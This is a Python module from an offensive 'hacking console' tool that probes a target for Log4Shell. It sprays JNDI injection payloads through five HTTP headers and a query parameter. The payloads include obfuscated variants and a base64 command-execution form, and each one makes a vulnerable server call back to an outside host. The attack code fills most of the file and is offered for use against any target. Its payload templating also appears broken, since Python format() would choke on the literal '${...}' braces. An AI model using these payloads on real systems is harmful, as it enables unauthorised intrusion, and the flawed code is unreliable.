# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/web_log4j.py — NEW FILE. Log4Shell detection.
import urllib.parse
import re
import threading
import socket
import time
from core.colors import C, module, info, found, warn, err, success, divider
from core.http import get_client

MODULE_INFO = {
    "name": "web_log4j",
    "category": "web",
    "description": "Log4Shell (CVE-2021-44228) — payload echo detection",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "TARGET": None,
    "COLLAB_HOST": "",       # your callback server (LDAP or HTTP)
    "TEST_INJECT": "yes",
}
REQUIRED = ["TARGET"]

# Log4Shell payloads — different injection vectors
PAYLOADS = [
    ("${jndi:ldap://{COLLAB}/a}"),
    ("${jndi:ldap://{COLLAB}/basic/Command/Base64/ZWNobyB3YW5kYV90ZXN0}"),
    ("${jndi:rmi://{COLLAB}/a}"),
    ("${${lower:j}ndi:ldap://{COLLAB}/a}"),
    ("${jndi:${lower:l}${lower:d}a${lower:p}://{COLLAB}/a}"),
]

# Where to inject
INJECT_POINTS = [
    ("header:X-Forwarded-For", lambda client, url, pl: client.get(url, headers={"X-Forwarded-For": pl})),
    ("header:User-Agent", lambda client, url, pl: client.get(url, headers={"User-Agent": pl})),
    ("header:Referer", lambda client, url, pl: client.get(url, headers={"Referer": pl})),
    ("header:X-Api-Version", lambda client, url, pl: client.get(url, headers={"X-Api-Version": pl})),
    ("header:Authorization", lambda client, url, pl: client.get(url, headers={"Authorization": pl})),
    ("param:q", lambda client, url, pl: client.get(url + ("&" if "?" in url else "?") + f"q={urllib.parse.quote(pl)}")),
]


def run(options, findings=None):
    target = options["TARGET"].strip()
    collab = options.get("COLLAB_HOST", "").strip()
    test_inject = options.get("TEST_INJECT", "yes").lower() == "yes"

    client = get_client(findings.workspace if findings else "default")
    module("LOG4SHELL (CVE-2021-44228)")
    info(f"Target: {target}")

    if not collab:
        err("COLLAB_HOST required — set COLLAB_HOST to your LDAP/HTTP callback server")
        info("example: COLLAB_HOST=mycollab.interact.sh")
        info("or use: python wanda.py  →  quick web_log4j target.com COLLAB_HOST=interact.sh-host")
        return

    info(f"Collab host: {collab}")
    info(f"Injection points: {len(INJECT_POINTS)} x {len(PAYLOADS)} payloads")
    warn("note: this sends real JNDI lookups to your collab host — target server will make LDAP requests")

    # build the probe list
    tests = []
    for point_name, point_fn in INJECT_POINTS:
        for payload_tpl in PAYLOADS:
            payload = payload_tpl.format(COLLAB=collab)
            tests.append((point_name, payload, point_fn))

    divider()
    info(f"sending {len(tests)} test payloads...")
    divider()

    for i, (point_name, payload, point_fn) in enumerate(tests, 1):
        try:
            r = point_fn(client, target, payload)
            status = r.status if r.ok else "error"
            info(f"  [{i}/{len(tests)}] {point_name:20} → status={status}")
        except Exception as e:
            warn(f"  [{i}/{len(tests)}] {point_name:20} → error: {e}")
        time.sleep(0.3)

    divider()
    info("check your collab server logs for incoming LDAP/RMI requests")
    info("if any appear → target is vulnerable to Log4Shell")
    if findings:
        findings.add_vuln({
            "type": "log4shell_probe_sent",
            "url": target,
            "detail": f"sent {len(tests)} JNDI lookups to {collab} — check collab logs",
        }, severity="INFO")
    success("Log4Shell probe complete — check collab logs")

    info("manual verify:")
    info(f"  1. curl 'http://{collab}/health'  (collab usually has a web dashboard)")
    info(f"  2. look for requests containing 'jndi' in User-Agent / X-Forwarded-For")
